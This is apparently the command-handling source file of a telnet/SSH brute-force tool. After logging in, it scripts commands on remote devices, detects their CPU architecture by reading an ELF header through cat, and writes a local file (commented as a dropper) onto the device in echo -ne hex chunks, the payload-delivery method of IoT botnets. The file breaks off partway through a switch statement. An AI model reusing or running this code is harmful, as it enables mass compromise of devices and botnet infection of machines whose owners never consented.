/*
* TELNET/SSH brutforce tools
* Solodov A. N. (hotSAN, SANshine)
* 2025
*/

#define _CRT_SECURE_NO_WARNINGS
#pragma warning(disable: 4996)

#if	defined(_WIN32)	|| defined(_WIN64)
# if  defined(_WINDOWS_) &&	!defined(_WINSOCK2API_)
#  error "Must stay	before windows.h!"
# endif
# include <winsock2.h>
# include <ws2tcpip.h>
# include <ws2def.h>
# include <ws2ipdef.h>
# include <wchar.h>

#define	gai_strerror gai_strerrorA



#define	SHUT_RD	   SD_RECEIVE
#define	SHUT_WR	   SD_SEND
#define	SHUT_RDWR  SD_BOTH

# pragma comment(lib, "Ws2_32.lib")
# pragma comment(lib, "Mswsock.lib")


# ifndef WSA_VERSION
#  define WSA_VERSION MAKEWORD(2, 2)
# endif

# include <io.h>

#define	MSG_NOSIGNAL 0

#define poll WSAPoll

#else
# include <stdio.h>
# include <sys/types.h>
# include <sys/socket.h>
# include <netinet/in.h>
# include <arpa/inet.h>
# include <netdb.h>
# include <unistd.h>
# include <poll.h>
# include <sys/ioctl.h>
# include <fcntl.h>
# include <unistd.h>
# include <sys/wait.h>
# include <netinet/tcp.h> //Provides declarations for tcp header
# include <netinet/ip.h>  //Provides declarations for ip header
# include <sys/eventfd.h>
# include <poll.h>
# define closesocket(socket)  close(socket)

#endif

#include <stdio.h>
#include <errno.h>
#include <string.h>
#include <malloc.h>

#include <fcntl.h>
#include <time.h>
#include <stdarg.h>
#include <stdlib.h>

#include "cmd_handlers.h"
#include "telnet.h"
#include "utils.h"
#include "main.h"


#define BUFFER_SIZE 4096

#define EI_NIDENT   16 // Side of e_ident in elf header
#define EI_DATA     5  // Offset endianness in e_ident

#define EE_NONE     0 // No endianness ????
#define EE_LITTLE   1 // Little endian
#define EE_BIG      2 // Big endian

#define ET_NOFILE   0 // None
#define ET_REL      1 // Relocatable file
#define ET_EXEC     2 // Executable file
#define ET_DYN      3 // Shared object file
#define ET_CORE     4 // Core file

/* These constants define the various ELF target machines */
#define EM_NONE         0
#define EM_M32          1
#define EM_SPARC        2
#define EM_386          3
#define EM_68K          4 // m68k
#define EM_88K          5 // m68k
#define EM_486          6 // x86
#define EM_860          7 // Unknown
#define EM_MIPS         8       /* MIPS R3000 (officially, big-endian only) */
/* Next two are historical and binaries and
modules of these types will be rejected by
Linux.  */
#define EM_MIPS_RS3_LE  10      /* MIPS R3000 little-endian */
#define EM_MIPS_RS4_BE  10      /* MIPS R4000 big-endian */

#define EM_PARISC       15      /* HPPA */
#define EM_SPARC32PLUS  18      /* Sun's "v8plus" */
#define EM_PPC          20      /* PowerPC */
#define EM_PPC64        21      /* PowerPC64 */
#define EM_SPU          23      /* Cell BE SPU */
#define EM_ARM          40      /* ARM 32 bit */
#define EM_SH           42      /* SuperH */
#define EM_SPARCV9      43      /* SPARC v9 64-bit */
#define EM_H8_300       46      /* Renesas H8/300 */
#define EM_IA_64        50      /* HP/Intel IA-64 */
#define EM_X86_64       62      /* AMD x86-64 */
#define EM_S390         22      /* IBM S/390 */
#define EM_CRIS         76      /* Axis Communications 32-bit embedded processor */
#define EM_M32R         88      /* Renesas M32R */
#define EM_MN10300      89      /* Panasonic/MEI MN10300, AM33 */
#define EM_OPENRISC     92     /* OpenRISC 32-bit embedded processor */
#define EM_BLACKFIN     106     /* ADI Blackfin Processor */
#define EM_ALTERA_NIOS2 113     /* Altera Nios II soft-core processor */
#define EM_TI_C6000     140     /* TI C6X DSPs */
#define EM_AARCH64      183     /* ARM 64 bit */
#define EM_TILEPRO      188     /* Tilera TILEPro */
#define EM_MICROBLAZE   189     /* Xilinx MicroBlaze */
#define EM_TILEGX       191     /* Tilera TILE-Gx */
#define EM_FRV          0x5441  /* Fujitsu FR-V */
#define EM_AVR32        0x18ad  /* Atmel AVR32 */

#pragma pack(push)
#pragma pack(1)

struct elf_hdr {
	uint8_t e_ident[EI_NIDENT];
	uint16_t e_type, e_machine;
	uint32_t e_version;
};



typedef struct cmd_handler_data_t {
	cmd_file_or_programm_t* cur_cmd;
	int cmd_index;
	union {
		struct {
			file_descriptor_t fd; //sended command offset
		} sndfile;

		struct {
			file_descriptor_t std_in;
			file_descriptor_t std_out;
			file_descriptor_t std_err;
			int id;
		} io_programm;

		struct {
			char is_cmd_sended;
			char is_true;
			char is_skip_elseif; /* is skip #elseif statment */
		} if_cond;

		//struct {
		//	long long start_waiting;
		//} write;

		struct {
			long long start_waiting;
		} wait;

		struct {
			char is_cmd_sended;
			char is_var_setted;
			char is_ctrl_c_sended;
			long long start_skip;
		} arch;

		struct {
			char is_cmd_sended;
			char str[32];
		} synch;
	};

	int rdbuf_sz;
	int wrbuf_sz;
	char rdbuf[8192];
	char wrbuf[8192];
} cmd_handler_data_t;

#pragma pack(pop)

cmd_file_or_programm_t** cmds = NULL;
int count_cmds = 0;

//long long write_cmd_wait_millisec = 2 * 1000; //2 seconds

static int set_next_cmd(cmd_handler_data_t* conn_data);
static void command_init(cmd_handler_data_t* conn_data);
static int cmd_consume_any_prompt(char *in_buf, int end_buf);
static int cmd_printf_to_buf(cmd_handler_data_t* conn_data, const char *fmt, ...);
static int cmd_wrbuf_flush(cmd_handler_data_t* conn_data, char* dest, int size_dest);
static int cmd_skip_if_statements(cmd_handler_data_t* conn_data, int index, int is_start);
static int cmd_buf_replace_args(scanner_connection* conn);
static int cmd_str_replace_args(scanner_connection* conn, char* dest, int* dest_len, int max_len);
//Handlers

static int cmd_open_handler(scanner_connection* conn) {
	conn->user_data_for_handlers = fastalloc_calloc(sizeof(cmd_handler_data_t));
	((cmd_handler_data_t*)conn->user_data_for_handlers)->rdbuf[0] = '\0';
	return 0;
}


static int cmd_write_handler(scanner_connection* conn, void const* _Buf, unsigned int _MaxCharCount) {
	cmd_handler_data_t* conn_data = (cmd_handler_data_t*)conn->user_data_for_handlers;

	if (conn_data->cmd_index == -1) {
		errno = ENOENT;
		return -1;
	}

	if (is_debug_cmds) {
		for (int i = 0; i < _MaxCharCount; i++) {
			putc(((char*)_Buf)[i], stdout);
			if (((char*)_Buf)[i] == '\0') { //sometimes here is zero
				int yy = 0;
			}
		}
	}

	int prompt_ending;
	char* dest_str = conn_data->rdbuf;
	int res, buf_sz = sizeof(conn->rdbuf) - 1;

	prompt_ending = cmd_consume_any_prompt(conn_data->rdbuf, conn_data->rdbuf_sz);

	if (
		conn_data->cur_cmd != NULL && 
		(
			(
				conn_data->cur_cmd->type == CMD_IF && 
				conn_data->if_cond.is_cmd_sended
			) || 
			(
				conn_data->cur_cmd->type == CMD_ELSEIF &&
				conn_data->if_cond.is_cmd_sended
			) ||
			(
				conn_data->cur_cmd->type == CMD_GET_ARCH &&
				conn_data->arch.is_cmd_sended
			) ||
			(
				conn_data->cur_cmd->type == CMD_SYNCH &&
				conn_data->synch.is_cmd_sended
			)
		)
	) {
		dest_str += conn_data->rdbuf_sz;
		buf_sz -= conn_data->rdbuf_sz;
	} else if (prompt_ending != -1) {
		for (int i = 0; i < _MaxCharCount; i++) {
			char c = ((char*)_Buf)[i];
			if (c == ' ' || c == '\t' || c == '\0')
				continue;
			goto lbl_continue1;
		}
		dest_str += conn_data->rdbuf_sz;
		buf_sz -= conn_data->rdbuf_sz;
	}
lbl_continue1:
	res = (_MaxCharCount >= buf_sz) ? buf_sz : _MaxCharCount;
	memcpy(dest_str, _Buf, res);
	if (dest_str == conn_data->rdbuf)
		conn_data->rdbuf_sz = 0;
	conn_data->rdbuf_sz += res;
	conn_data->rdbuf[conn_data->rdbuf_sz] = '\0';


	if (conn_data->cur_cmd != NULL) {
		switch (conn_data->cur_cmd->type) {
		case CMD_PROGRAMM:
			if ((conn_data->io_programm.id != -1) && (conn_data->io_programm.std_in != INVALID_FD)) {
				int written = file_write(conn_data->io_programm.std_in, _Buf, _MaxCharCount);
				if (written == -1) {
					if (sock_is_would_block()) {
						errno = EINTR;
						return -1;
					}
					//nonblock_printf("\n\terr: %i %s\n", (int)errno, strerror(errno));

					fd_close(conn_data->io_programm.std_in);
					conn_data->io_programm.std_in = INVALID_FD;

					if (conn_data->io_programm.std_out == INVALID_FD) {
						set_next_cmd(conn_data);
					}
					errno = EINTR;
					return -1;
				}
				return written;
			}
			break;
		case CMD_IF:
		case CMD_ELSEIF: {
			prompt_ending = cmd_consume_any_prompt(conn_data->rdbuf, conn_data->rdbuf_sz);
			if (prompt_ending == -1 || !conn_data->if_cond.is_cmd_sended)
				break;

			char* str = conn_data->rdbuf;
			int end_str = prompt_ending;
			for (int i = prompt_ending, j; i >= 0; i--) {
				if (str[i] == '\n') {
					for (j = i; j >= 0 && (str[j] == ' ' || str[j] == '\t' || str[j] == '\r' || str[j] == '\n'); j--);
					if (str[j] == '1') {
						conn_data->if_cond.is_true = 1;
						break;
					} else if (str[j] == '0') {
						conn_data->if_cond.is_true = 0;
						break;
					}
					break;
				}
			}
			if (conn_data->if_cond.is_true == 1) {
				set_next_cmd(conn_data);
			} else if (conn_data->if_cond.is_true == 0) {
				int cmd_index = cmd_skip_if_statements(conn_data, conn_data->cmd_index + 1, 1);
				if (cmd_index == -1) {
					if (is_debug_cmds) {
						nonblock_printf("\n\terror if statement: \"%s\"\n", conn_data->cur_cmd->if_cond.cond);
					}
					errno = ENOENT;
					return -1;
				}
				if (cmds[cmd_index]->type == CMD_ELSE) {
					cmd_index++;
					if (cmd_index >= count_cmds) {
						if (is_debug_cmds) {
							nonblock_printf("\n\terror else statement: \"%s\"\n", conn_data->cur_cmd->if_cond.cond);
						}
						errno = ENOENT;
						return -1;
					}
				}
				conn_data->cur_cmd = cmds[conn_data->cmd_index = cmd_index];
				command_init(conn_data);
				if (cmds[cmd_index]->type == CMD_ELSEIF) {
					/* set not skip #elseif */
					conn_data->if_cond.is_skip_elseif = 0;
				}
			}

		} break;
		case CMD_GET_ARCH: {
			struct elf_hdr* ehdr;
			char* arch;
			if (conn_data->arch.is_cmd_sended) {
				if (conn_data->arch.is_var_setted) {
					if(
						((time_millisec() - conn_data->arch.start_skip) > (60 * 1000)) ||
						((time(NULL) - conn->last_recv) > 5)
					)
						set_next_cmd(conn_data);
					conn_data->rdbuf_sz = 1;
					conn_data->rdbuf[0] = '$';
					conn_data->rdbuf[1] = '\0';
					goto lbl_exit;
				} 
				if (conn_data->rdbuf_sz >= sizeof(struct elf_hdr)) {
					int elf_offset = util_memsearch(conn_data->rdbuf, conn_data->rdbuf_sz, "ELF", sizeof("ELF") - 1);
					if (elf_offset == -1 || (conn_data->rdbuf_sz - (elf_offset - 4)) < sizeof(struct elf_hdr))
						break;
					elf_offset -= 4;
					ehdr = (struct elf_hdr *)(conn_data->rdbuf + elf_offset);
					switch (ehdr->e_ident[EI_DATA]) {
					case EE_NONE:
						goto lbl_exit;
					case EE_BIG:
						if (*((uint32_t*)"\x01\x02\x03\x04") == 0x04030201) //is little indian
							ehdr->e_machine = htons(ehdr->e_machine);
						break;
					case EE_LITTLE:
						if (*((uint32_t*)"\x01\x02\x03\x04") == 0x01020304)//is big indian
							ehdr->e_machine = htons(ehdr->e_machine);
						break;
					}
					/* arm mpsl spc m68k ppc x86 mips sh4 */
					if (ehdr->e_machine == EM_ARM || ehdr->e_machine == EM_AARCH64)
						arch = "armv7l";
					else if (ehdr->e_machine == EM_MIPS || ehdr->e_machine == EM_MIPS_RS3_LE)
					{
						if (ehdr->e_ident[EI_DATA] == EE_LITTLE)
							arch = "mipsel";
						else
							arch = "mips";
					}
					else if (ehdr->e_machine == EM_386 || ehdr->e_machine == EM_486 || ehdr->e_machine == EM_860 || ehdr->e_machine == EM_X86_64)
						arch = "x86";
					else if (ehdr->e_machine == EM_SPARC || ehdr->e_machine == EM_SPARC32PLUS || ehdr->e_machine == EM_SPARCV9)
						arch = "sparc";
					else if (ehdr->e_machine == EM_68K || ehdr->e_machine == EM_88K)
						arch = "m68k";
					else if (ehdr->e_machine == EM_PPC || ehdr->e_machine == EM_PPC64)
						arch = "powerpc";
					else if (ehdr->e_machine == EM_SH)
						arch = "sh4";
					else
						arch = "none";
					char* dst = ((conn_data->cur_cmd->arch.var_name[0] == '$') ? (conn_data->cur_cmd->arch.var_name + 1) : conn_data->cur_cmd->arch.var_name);
					cmd_args_set(conn->args, conn->args_count, dst, arch);
					conn_data->arch.is_var_setted = 1;
					conn_data->arch.start_skip = time_millisec();
				}
			}
		} break;
		case CMD_SYNCH: {
			if (conn_data->synch.is_cmd_sended) {
				int l = strlen(conn_data->synch.str);
				if (conn_data->rdbuf_sz >= l) {
					/*Is have synchronization string, then set to next cmd */
					int str_offset = util_memsearch(conn_data->rdbuf, conn_data->rdbuf_sz, conn_data->synch.str, l);
					if (str_offset == -1) {
						int s = conn_data->rdbuf_sz;
						conn_data->rdbuf_sz = l;
						memmove(conn_data->rdbuf, conn_data->rdbuf + s - l, l);
						break;
					}
					conn_data->rdbuf_sz -= str_offset;
					memmove(conn_data->rdbuf, conn_data->rdbuf + str_offset, conn_data->rdbuf_sz);
					set_next_cmd(conn_data);
				}
			}
		} break;
		}
	}
	lbl_exit:
	return res;
}

static void command_init(cmd_handler_data_t* conn_data) {
	switch (conn_data->cur_cmd->type) {
	case CMD_SEND_FILE:
		conn_data->sndfile.fd = INVALID_FD;
		break;
	case CMD_PROGRAMM:
		conn_data->io_programm.id = -1;
		conn_data->io_programm.std_err = INVALID_FD;
		conn_data->io_programm.std_in = INVALID_FD;
		conn_data->io_programm.std_out = INVALID_FD;
		break;
	case CMD_IF:
	case CMD_ELSEIF:
		conn_data->if_cond.is_cmd_sended = 0;
		conn_data->if_cond.is_true = -1;
		conn_data->if_cond.is_skip_elseif = 1; /* skip #elseif by default*/
		break;
	//case CMD_WRITE:
	//	conn_data->write.start_waiting = time_millisec();
	//	break;
	case CMD_GET_ARCH:
		conn_data->arch.is_cmd_sended = 0;
		conn_data->arch.is_var_setted = 0;
		conn_data->arch.is_ctrl_c_sended = 0;
		break;
	case CMD_SYNCH:
		conn_data->synch.is_cmd_sended = 0;
		break;
	case CMD_WAIT:
		conn_data->wait.start_waiting = time_millisec();
		break;
	}
}

static int set_next_cmd(cmd_handler_data_t* conn_data) {
	if (conn_data->cmd_index == -1)
		return 0;
	conn_data->cmd_index++;
	if (conn_data->cmd_index < count_cmds) {
		conn_data->cur_cmd = cmds[conn_data->cmd_index];
		command_init(conn_data);
	}
	else {
		conn_data->cur_cmd = NULL;
		conn_data->cmd_index = -1;
	}
	return 1;
}

static int cmd_printf_to_buf(cmd_handler_data_t* conn_data, const char *fmt, ...) {
	va_list args;
	int len;
	va_start(args, fmt);
	len = vsnprintf(conn_data->wrbuf + conn_data->wrbuf_sz, sizeof(conn_data->wrbuf) - conn_data->wrbuf_sz, fmt, args);
	va_end(args);
	conn_data->wrbuf_sz += len;
	return len;
}

static int cmd_puts_to_buf(cmd_handler_data_t* conn_data, const char *src_string, int src_len) {
	int len = (src_len >= 0)? src_len: strlen(src_string);
	len = (len > (sizeof(conn_data->wrbuf) - conn_data->wrbuf_sz)) ? (sizeof(conn_data->wrbuf) - conn_data->wrbuf_sz) : len;
	memcpy(conn_data->wrbuf + conn_data->wrbuf_sz, src_string, len);
	conn_data->wrbuf_sz += len;
	return len;
}

static int cmd_search_arg_var(char* src, int src_len, int* result_len) {
	int i;
	for (i = 0; i < src_len; i++) {
		if (src[i] == '$') {
			*result_len = src_len - i;
			return i;
		}
	}
	return -1;
}

static int cmd_buf_replace_args(scanner_connection* conn) {
	cmd_handler_data_t* conn_data = (cmd_handler_data_t*)conn->user_data_for_handlers;
	return cmd_str_replace_args(conn, conn_data->wrbuf, &conn_data->wrbuf_sz, sizeof(conn_data->wrbuf));
}

static int cmd_str_replace_args(scanner_connection* conn, char* dest, int* dest_len, int max_len) {
	cmd_handler_data_t* conn_data = (cmd_handler_data_t*)conn->user_data_for_handlers;
	if (conn->args_count > 0) {
		int i;
		int var_name_len = 0, var_len2;
		for (i = 0;;) {
			int srch_res = cmd_search_arg_var(dest + i, *dest_len - i, &var_name_len);
			if (srch_res != -1) {
				srch_res += i;
				char* var_name = dest + srch_res + 1;
				for (int j = 0; j < conn->args_count; j++) {
					int var_len2 = strlen(conn->args[j].name);
					int var_len3 = var_len2 + 1;
					if ((var_name_len >= var_len2) && (memcmp(conn->args[j].name, var_name, var_len2) == 0)) {
						int val_len = strlen(conn->args[j].val);
						if ((*dest_len + (val_len - var_len3)) > max_len)
							break;
						memmove(dest + srch_res + var_len3 + (val_len - var_len3), dest + srch_res + var_len3, *dest_len - srch_res - var_len3);
						memcpy(dest + srch_res, conn->args[j].val, val_len);
						*dest_len += (val_len - var_len3);
						i = srch_res + val_len;
						goto lbl_continue;
					}
				}
				i = srch_res + 1;
			} else {
				break;
			}
		lbl_continue:;
		}
	}
	return 0;
}

static int cmd_wrbuf_flush(cmd_handler_data_t* conn_data, char* dest, int size_dest) {
	int ret = (conn_data->wrbuf_sz > size_dest)? size_dest : conn_data->wrbuf_sz;
	memcpy(dest, conn_data->wrbuf, ret);
	conn_data->wrbuf_sz -= ret;
	memmove(conn_data->wrbuf, conn_data->wrbuf + ret, conn_data->wrbuf_sz);
	return ret;
}

static int cmd_read_handler(scanner_connection* conn, void* _DstBuf, unsigned int _MaxCharCount) {
	cmd_handler_data_t* conn_data = (cmd_handler_data_t*)conn->user_data_for_handlers;

	if (conn_data == NULL || conn_data->cmd_index == -1 || count_cmds == 0)
		return 0;

	if (conn_data->cur_cmd == NULL) {
		conn_data->cur_cmd = cmds[0];
		conn_data->cmd_index = 0;
		command_init(conn_data);
	}


	int prompt_ending = cmd_consume_any_prompt(conn_data->rdbuf, conn_data->rdbuf_sz); //is last char is cmd promt
	if (_DstBuf == NULL) {
		if(
			prompt_ending != -1 ||
			conn_data->cur_cmd->type == CMD_PROGRAMM ||
			conn_data->cur_cmd->type == CMD_WRITE ||
			conn_data->cur_cmd->type == CMD_WAIT ||
			conn_data->cur_cmd->type == CMD_CTRL_C
		) 
			return _MaxCharCount;
		goto lbl_exit_eintr;
	}

	int flush_size = cmd_wrbuf_flush(conn_data, _DstBuf, _MaxCharCount);
	if (flush_size > 0)
		return flush_size;

	if (
		prompt_ending == -1 &&
		conn_data->cur_cmd->type != CMD_PROGRAMM && 
		conn_data->cur_cmd->type != CMD_WRITE &&
		conn_data->cur_cmd->type != CMD_WAIT &&
		conn_data->cur_cmd->type != CMD_CTRL_C
	) {
		goto lbl_exit_eintr;
	}

	switch (conn_data->cur_cmd->type) {
	case CMD_COMMAND: {
		cmd_puts_to_buf(conn_data, conn_data->cur_cmd->command.val, conn_data->cur_cmd->command.len);
		cmd_buf_replace_args(conn);
		set_next_cmd(conn_data);
		int ret = cmd_wrbuf_flush(conn_data, _DstBuf, _MaxCharCount);
		conn_data->rdbuf_sz = 0;
		conn_data->rdbuf[0] = '\0';
		return ret;
	} break;
	case CMD_SEND_FILE: {
		if (conn_data->sndfile.fd == INVALID_FD) {
			//echo -ne 'hex' [>]> path/FN_DROPPER
			//echo -ne "\x66\x6f\x6f" > byte_file
			char buf[1024];
			int len = 0;
			for (; conn_data->cur_cmd->send_file.local_src_file[len] != '\0'; len++);
			len++;
			memcpy(buf, conn_data->cur_cmd->send_file.local_src_file, len);
			cmd_str_replace_args(conn, buf, &len, sizeof(buf) - 1);

			conn_data->sndfile.fd = file_open(buf, O_RDONLY | O_BINARY, 0666);
			if (conn_data->sndfile.fd == INVALID_FD) {
				if (is_debug_cmds) {
					nonblock_printf("\n\tnot opened file: \"%s\"\n", buf);
					nonblock_printf("\terr: %i %s\n", (int)errno, strerror(errno));
				}
				conn_data->rdbuf_sz = 0;
				conn_data->rdbuf[0] = '\0';
				return 0;
			}
			cmd_printf_to_buf(conn_data, "echo -ne ''>\"%s\"\n", conn_data->cur_cmd->send_file.remote_dst_file);
			cmd_buf_replace_args(conn);
			int ret = cmd_wrbuf_flush(conn_data, _DstBuf, _MaxCharCount);
			conn_data->rdbuf_sz = 0;
			conn_data->rdbuf[0] = '\0';
			return ret;
		} else {
			char fbuf[64];
			int readed = file_read(conn_data->sndfile.fd, fbuf, 40);
			if (readed > 0) {
				cmd_printf_to_buf(conn_data, "echo -ne '");
				for (int i = 0; i < readed; i++) {
					cmd_printf_to_buf(conn_data, "\\x%02x", (unsigned int)((unsigned char)fbuf[i]));
				}
				cmd_printf_to_buf(conn_data, "'>>\"%s\"\n", conn_data->cur_cmd->send_file.remote_dst_file);
				cmd_buf_replace_args(conn);
				int ret = cmd_wrbuf_flush(conn_data, _DstBuf, _MaxCharCount);
				conn_data->rdbuf_sz = 0;
				conn_data->rdbuf[0] = '\0';
				return ret;
			} else {
				fd_close(conn_data->sndfile.fd);
				set_next_cmd(conn_data);
				errno = EINTR;
				return -1;
			}

		}
	} break;
	case CMD_PROGRAMM: {
		if (conn_data->io_programm.id == -1) {
			file_descriptor_t wr_programm;
			file_descriptor_t rd_programm;
			char buf[2048];
			int len;

			if (!pipe_create(&conn_data->io_programm.std_out, &rd_programm, O_NONBLOCK | O_RDONLY, O_NONBLOCK | O_WRONLY)) {
				if (is_debug_cmds) {
					nonblock_printf("\n\tnot created pipe for programm: %s\n", conn_data->cur_cmd->run_local_programm.path);
					nonblock_printf("\terr: %i %s\n", (int)errno, strerror(errno));
				}
				conn_data->rdbuf_sz = 0;
				conn_data->rdbuf[0] = '\0';
				return 0;
			}
			if (!pipe_create(&wr_programm, &conn_data->io_programm.std_in, O_NONBLOCK | O_RDONLY, O_NONBLOCK | O_WRONLY)) {
				if (is_debug_cmds) {
					nonblock_printf("\n\tnot created pipe for programm: %s\n", conn_data->cur_cmd->run_local_programm.path);
					nonblock_printf("\terr: %i %s\n", (int)errno, strerror(errno));
				}
				fd_close(conn_data->io_programm.std_out);
				conn_data->io_programm.std_out = INVALID_FD;
				fd_close(rd_programm);
				conn_data->rdbuf_sz = 0;
				conn_data->rdbuf[0] = '\0';
				return 0;
			}
			conn_data->io_programm.std_err = conn_data->io_programm.std_in;
			char** argv = malloc(sizeof(char*) * 60);

			
			for (len = 0; conn_data->cur_cmd->run_local_programm.args[len] != '\0'; len++);
			len++;
			memcpy(buf, conn_data->cur_cmd->run_local_programm.args, len);
			cmd_str_replace_args(conn, buf, &len, sizeof(buf) - 1);

			char* pos = buf;
			char* begin, *end;
			int i = 0;
			for (; (i < 60) && read_file_path_from_string(pos, -1, &begin, &end); i++) {
				argv[i] = malloc((end - begin) + 1);
				strncpy(argv[i], begin, end - begin);
				argv[i][end - begin] = '\0';
				if (*end == '\"')
					end++;
				pos = end;
			}
			argv[i] = NULL;

			for (len = 0; conn_data->cur_cmd->run_local_programm.path[len] != '\0'; len++);
			len++;
			memcpy(buf, conn_data->cur_cmd->run_local_programm.path, len);
			cmd_str_replace_args(conn, buf, &len, sizeof(buf) - 1);

			conn_data->io_programm.id = process_create(
				buf,
				argv,
				NULL,
				NULL,
				wr_programm,
				rd_programm,
				rd_programm,
				NULL,
				0
			);
			for (i = 0; argv[i]; i++)
				free(argv[i]);
			free(argv);
			fd_close(rd_programm);
			fd_close(wr_programm);

			if (conn_data->io_programm.id == -1) {
				if (is_debug_cmds) {
					nonblock_printf("\n\tprogramm not running: %s\n", buf);
					nonblock_printf("\terr: %i %s\n", (int)errno, strerror(errno));
				}
				fd_close(conn_data->io_programm.std_out);
				conn_data->io_programm.std_err = conn_data->io_programm.std_out = INVALID_FD;
				fd_close(conn_data->io_programm.std_in);
				conn_data->io_programm.std_in = INVALID_FD;
				conn_data->rdbuf_sz = 0;
				conn_data->rdbuf[0] = '\0';
				return 0;
			}
		}
		if ((conn_data->io_programm.id != -1) && (conn_data->io_programm.std_out != INVALID_FD)) {
			int readed = file_read(conn_data->io_programm.std_out, _DstBuf, _MaxCharCount);
			if (readed == -1) {
				if (sock_is_would_block()) {
					goto lbl_exit_eintr;
				}
				//nonblock_printf("\n\terr: %i %s\n", (int)errno, strerror(errno));

				fd_close(conn_data->io_programm.std_out);
				conn_data->io_programm.std_err = conn_data->io_programm.std_out = INVALID_FD;

				if (conn_data->io_programm.std_in == INVALID_FD) {
					set_next_cmd(conn_data);
				}
				goto lbl_exit_eintr;
			} else if (readed == 0) {
				goto lbl_exit_eintr;
			}
			conn_data->rdbuf_sz = 0;
			conn_data->rdbuf[0] = '\0';
			return readed;
		}
		//
	} break;
	case CMD_IF: {
	lbl_send_if_cond:
		if (!conn_data->if_cond.is_cmd_sended) {
				cmd_printf_to_buf(conn_data, "if %s; then echo 1; else echo 0; fi\n", conn_data->cur_cmd->if_cond.cond);
				cmd_buf_replace_args(conn);
				int ret = cmd_wrbuf_flush(conn_data, _DstBuf, _MaxCharCount);
				conn_data->if_cond.is_cmd_sended = 1;
				conn_data->rdbuf_sz = 0;
				conn_data->rdbuf[0] = '\0';
				return ret;
		}
		goto lbl_exit_eintr;
	} break;
	case CMD_ELSEIF: {
		if (!conn_data->if_cond.is_skip_elseif)
			goto lbl_send_if_cond;
	} case CMD_ELSE: {
		int cmd_index = cmd_skip_if_statements(conn_data, conn_data->cmd_index + 1, (conn_data->cur_cmd->type == CMD_ELSEIF)?0:1);
		if (cmd_index == -1 || cmd_index >= count_cmds) {
			if (is_debug_cmds) {
				if(conn_data->cur_cmd->type == CMD_ELSEIF)
					nonblock_printf("\n\terror elseif statement %s\n", conn_data->cur_cmd->if_cond.cond);
				else
					nonblock_printf("\n\terror else statement\n");
			}
			return 0;
		}
		conn_data->cur_cmd = cmds[conn_data->cmd_index = cmd_index];
		command_init(conn_data);
	} break;
	case CMD_END_IF: {
		set_next_cmd(conn_data);
	} break;
	case CMD_WRITE: {
		//if ((time_millisec() - conn_data->write.start_waiting) <= write_cmd_wait_millisec)
		//	goto lbl_exit_eintr;
		cmd_puts_to_buf(conn_data, conn_data->cur_cmd->write.val, conn_data->cur_cmd->write.len);
		cmd_buf_replace_args(conn);
		set_next_cmd(conn_data);
		int ret = cmd_wrbuf_flush(conn_data, _DstBuf, _MaxCharCount);
		conn_data->rdbuf_sz = 0;
		conn_data->rdbuf[0] = '\0';
		return ret;
	} break;
	case CMD_EXIT: {
		char buf[2048];
		int len = conn_data->cur_cmd->exit.len + 1;
		memcpy(buf, conn_data->cur_cmd->exit.print_str, len);
		cmd_str_replace_args(conn, buf, &len, sizeof(buf) - 1);
		nonblock_puts(buf);
		//nonblock_puts("\n");
		conn->is_complited = 1;
		conn_data->rdbuf_sz = 0;
		conn_data->rdbuf[0] = '\0';
		return 0;
	} break;
	case CMD_LABEL: {
		set_next_cmd(conn_data);
	} break;
	case CMD_GOTO: {
		int i;
		for (i = 0; i < count_cmds; i++) {
			if ((cmds[i]->type == CMD_LABEL) && !strcmp(cmds[i]->label.val, conn_data->cur_cmd->goto_label.val))
				break;
		}
		if (i == count_cmds) {
			nonblock_printf("\n\terror: not have goto label \"%s\"\n", conn_data->cur_cmd->goto_label.val);
			return 0;
		} else {
			conn_data->cur_cmd = cmds[conn_data->cmd_index = i];
			command_init(conn_data);
		}
	} break;
	case CMD_SET: {
		char* dst;
		char src[2048];
		int len;
		dst = ((conn_data->cur_cmd->set.dst[0] == '$') ? (conn_data->cur_cmd->set.dst + 1) : conn_data->cur_cmd->set.dst);
		strcpy(src, conn_data->cur_cmd->set.src);
		len = strlen(src) + 1;
		cmd_str_replace_args(conn, src, &len, sizeof(src) - 1);
		cmd_args_set(conn->args, conn->args_count, dst, src);
		set_next_cmd(conn_data);
	} break;
	case CMD_GET_ARCH: {
		if (!conn_data->arch.is_cmd_sended) {
			cmd_printf_to_buf(conn_data, "cat %s\n", conn_data->cur_cmd->arch.remote_binary);
			int ret = cmd_wrbuf_flush(conn_data, _DstBuf, _MaxCharCount);
			conn_data->arch.is_cmd_sended = 1;
			conn_data->rdbuf_sz = 0;
			conn_data->rdbuf[0] = '\0';
			return ret;
		} 
		if (conn_data->arch.is_var_setted) { /* is remote arch getted and variable setted */
			if (
				((time_millisec() - conn_data->arch.start_skip) > (60 * 1000)) ||
				((time(NULL) - conn->last_recv) > 5)
			)
				set_next_cmd(conn_data);
			conn_data->rdbuf_sz = 1;
			conn_data->rdbuf[0] = '$';
			conn_data->rdbuf[1] = '\0';
			if (!conn_data->arch.is_ctrl_c_sended) {
				conn_data->arch.is_ctrl_c_sended = 1;
				cmd_puts_to_buf(conn_data, "\x03", sizeof("\x03") - 1); /* send ctrl+c */
				return cmd_wrbuf_flush(conn_data, _DstBuf, _MaxCharCount);
			}
		}
		goto lbl_exit_eintr;
	} break;
	case CMD_LRECV: {
		conn->last_recv_wait_time = conn_data->cur_cmd->lrecv.wait_sec;
		set_next_cmd(conn_data);
	} break;
	case CMD_MLTSES: {
		conn->max_live_time_ses = conn_data->cur_cmd->mltses.wait_sec;
		set_next_cmd(conn_data);
	} break;
	case CMD_SYNCH: {
		if (!conn_data->synch.is_cmd_sended) {
			int id = rand() * rand() + rand();
			snprintf(conn_data->synch.str, sizeof(conn_data->synch.str) - 1, "synch_%u", (unsigned int)id);
			conn_data->synch.str[sizeof(conn_data->synch.str) - 1] = '\0';
			cmd_printf_to_buf(conn_data, "echo -ne '");
			for (int i = 0; conn_data->synch.str[i]; i++)
				cmd_printf_to_buf(conn_data, "\\x%02x", (unsigned int)((unsigned char)conn_data->synch.str[i]));
			cmd_printf_to_buf(conn_data, "'\n");

			int ret = cmd_wrbuf_flush(conn_data, _DstBuf, _MaxCharCount);
			conn_data->synch.is_cmd_sended = 1;
			conn_data->rdbuf_sz = 0;
			conn_data->rdbuf[0] = '\0';
			return ret;
		}
		goto lbl_exit_eintr;
	} break;
	case CMD_WAIT: {
		if ((time_millisec() - conn_data->wait.start_waiting) <= conn_data->cur_cmd->wait.wait_millisec)
			goto lbl_exit_eintr;
		set_next_cmd(conn_data);
	} break;
	case CMD_CTRL_C: {
